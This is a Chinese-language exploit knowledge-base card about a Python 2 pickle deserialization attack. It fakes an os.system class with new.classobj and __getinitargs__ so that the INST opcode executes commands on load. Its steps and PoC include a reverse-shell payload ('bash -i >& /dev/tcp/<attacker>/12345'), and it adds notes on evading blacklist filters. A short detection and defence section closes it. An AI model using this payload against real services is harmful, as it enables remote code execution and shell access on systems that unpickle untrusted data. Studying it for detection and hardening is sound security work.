---
id: web-python-deserialization-pickle-new-classobj-getinitargs-inst-call
title: pickle 用 new.classobj 伪造 __module__='os' 的 'system' 类：实例经 __getinitargs__ 带出命令元组，反序列化 INST 指令解析到真 os.system 并直接调用
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-new-classobj-getinitargs-inst-os-system
tags:
- python
- python2
- pickle
- deserialization
- new.classobj
- getinitargs
- inst
- code-exec
- opcode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:53:13+08:00'
  notes: '已对照原文 0x04 节核对：payload=pickle.dumps(new.classobj(\"system\", (), {\"__getinitargs__\": lambda self,arg=(...):arg, \"__module__\": \"os\"})()) 与 pickle.loads 触发、lambda 可换 new.function/types.FunctionType 的提示均与原文一致。修正两处：(1) 步骤 2 原写载荷形如 cos\\nsystem\\n... 有误（c 为 GLOBAL 且不会触发调用），按协议 0 旧式类实例路径改为 i(INST) 指令 + os/system 两行 + __getinitargs__ 参数元组 + BUILD；(2) PoC 中的反弹地址/重定向与原文 0x04 节对齐(127.0.0.1:12345、0<&1 2>&1)。已同步 staging 同名卡。无受影响版本表述，未设置。dedup 唯一 duplicate 为卡片自身。未在本地复现。'
url: /docs/web/python/deserialization/web-python-deserialization-pickle-new-classobj-getinitargs-inst-call/
draft: false
kb_aliases:
- new.classobj pickle
- __getinitargs__ pickle
- pickle INST 调 os.system
- 伪造同名类 pickle
- new.module 伪装类
---

## 一句话结论

Python 2 的 `new.classobj('system', (), {'__getinitargs__': lambda self, arg=('cmd',): arg, '__module__': 'os'})()` 造出一个"名字叫 `os.system`"的旧式类实例：pickle 序列化它时只记录 `INST` 的模块名 `os`、对象名 `system` 和 `__getinitargs__` 返回的参数元组；`pickle.loads` 时 `INST` 会 `find_class('os','system')` 解析到真正的 `os.system` 函数并 `klass(*args)` 调用它——于是反序列化即执行命令，载荷里不出现 `os.system` 的 GLOBAL 写法。

## 原理

- 旧式类实例走 pickle 协议 0/1 的 `INST` 指令（opcode `i`）：流里只写类所在的 `__module__` 和类名，再写一个由 `__getinitargs__` 方法给出的参数元组（`save_inst` 调 `obj.__getinitargs__()` 拿元组）。
- 反序列化端 `load_inst` 用 `find_class(module, name)` 解析 `(module, name)`，然后 `_instantiate(klass, args)` 直接做 `klass(*args)`。
- 正常类走这条路径得到的是"重建实例"；但 `new.classobj` 允许把类名和 `__module__` 伪造成任意库函数的名字。伪造 `'system'` + `__module__='os'` 后，`find_class('os','system')` 取到的是 `os.system`（不是类，是内置函数），`_instantiate` 对非 type 的 callable 照样 `klass(*args)` → `os.system('bash -c ...')`。
- 类对象本身（含那个 lambda）不会被序列化进载荷——`save_inst` 只按 `__module__`/`__name__` 记名字，所以 lambda 无需可 pickle；原文也提示 lambda 可换成 `new.function` 或 `types.FunctionType` 构造。
- 推而广之，`new` 模块里的 `new.function`、`new.classobj`、`new.code`、`new.instancemethod` 等构造器都可以按"伪造成已有库里的名字"的思路转成调用原函数/原类的利用。

## 触发条件

- 目标运行在 Python 2（`new.classobj` 构造旧式类、`__getinitargs__` 协议只在旧式类路径生效；Python 3 已移除 `new` 模块）。
- 攻击者可控 `pickle.loads` 的输入，且载荷走协议 0/1 的 `INST` 路径（原文载荷由 `pickle.dumps` 默认协议 0 生成）。
- 适合需要避免在载荷文本里直接写 `os\nsystem` GLOBAL 或黑名单只盯着 `__reduce__`/`os.system` 的场景（载荷中仍会出现 `os`/`system` 两行，但语义是 INST 的类名而非 GLOBAL）。

## 利用步骤

1. 构造伪装类并实例化（Python 2）：
   ```python
   import new, pickle
   cls = new.classobj('system', (),
       {'__getinitargs__': lambda self, arg=('bash -c "bash -i >& /dev/tcp/<attacker>/12345 0<&1 2>&1"',): arg,
        '__module__': 'os'})
   payload = pickle.dumps(cls())
   ```
2. `pickle.dumps` 输出协议 0 的旧式类实例流：以 `i`（INST）指令开头，紧跟 `os` / `system` 两行（模块名/类名，即 `ios\nsystem\n`），随后是 `__getinitargs__` 返回的命令参数元组与实例状态，末尾 `b`（BUILD）——`INST` 记下 `os`/`system`，反序列化时以该参数元组调用解析出的真 `os.system`。
3. 把 `payload` 交给目标的 `pickle.loads`：`load_inst` → `find_class('os','system')` → 真 `os.system` → `_instantiate` 执行 `os.system('<cmd>')` → 反弹 shell。
4. 若需换掉 lambda，可用 `new.function`/`types.FunctionType` 构造 `__getinitargs__` 函数对象（原文：lambda 语句也可以换成上述提到的 `new.function` 或是 `types.FunctionType` 的构造）。

## PoC

```python
# 原文 PoC（Python 2）
payload = pickle.dumps(new.classobj('system', (), {
    '__getinitargs__': lambda self, arg=('bash -c "bash -i >& /dev/tcp/127.0.0.1/12345 0<&1 2>&1"',): arg,
    '__module__': 'os'
})())
pickle.loads(payload)
```

```text
# 载荷形态示意（协议 0 旧式类实例路径）
# 以 INST 指令开头：i<module>\n<name>\n，模块名/类名两行即 'os' / 'system'
# 其后是由 __getinitargs__ 返回并序列化的参数（命令字符串元组），
# 反序列化时 load_inst 用 find_class(module, name) 解析出真 os.system，
# 再以该参数元组调用 klass(*args)。
```

## 变体与关联

- 同文其它构造：`types.FunctionType`/`new.function` + `marshal.loads` 重建 code 对象见 [[web-python-deserialization-pickle-marshal-functiontype-code-exec]]；py2 `input()`+`StringIO` 见 [[web-python-deserialization-pickle-py2-input-stringio-stdin-eval]]；`flask.templating.render_template_string` 构造 SSTI 见 [[web-python-deserialization-pickle-flask-render-template-string-ssti]]。
- INST/OBJ 指令的绕过用法（黑名单不拦截 `i`/`o` 时）见 [[web-python-deserialization-pickle-inst-obj-reduce-filter-bypass]]；协议 0 opcode 原语对照见 [[web-python-deserialization-pker-opcode-primitives]]。
- 思路延伸：`new.classobj` 之外，`new.function`、`new.code`、`new.instancemethod`、`new.module` 都能以类似"名字伪装 + 反序列化重建"方式拼出对原库对象的调用。

## 检测与防御

- 检测：协议 0 载荷中的 `INST`（`i`）指令指向非类模块绑定（如 `os\nsystem`）及 `__getinitargs__` 痕迹；对 `pickle.loads` 输入做 `pickletools.genops` 检查 INST 目标是否属于允许的模型类。
- 防御：升级到 Python 3 / 不再反序列化不可信数据；使用 `RestrictedUnpickler` 白名单模块与名称（只放业务模型类，禁止 `os`、`new`、`__builtin__` 等）；对 `find_class` 返回值校验 `isinstance(klass, type)` 且属于预期模型类。
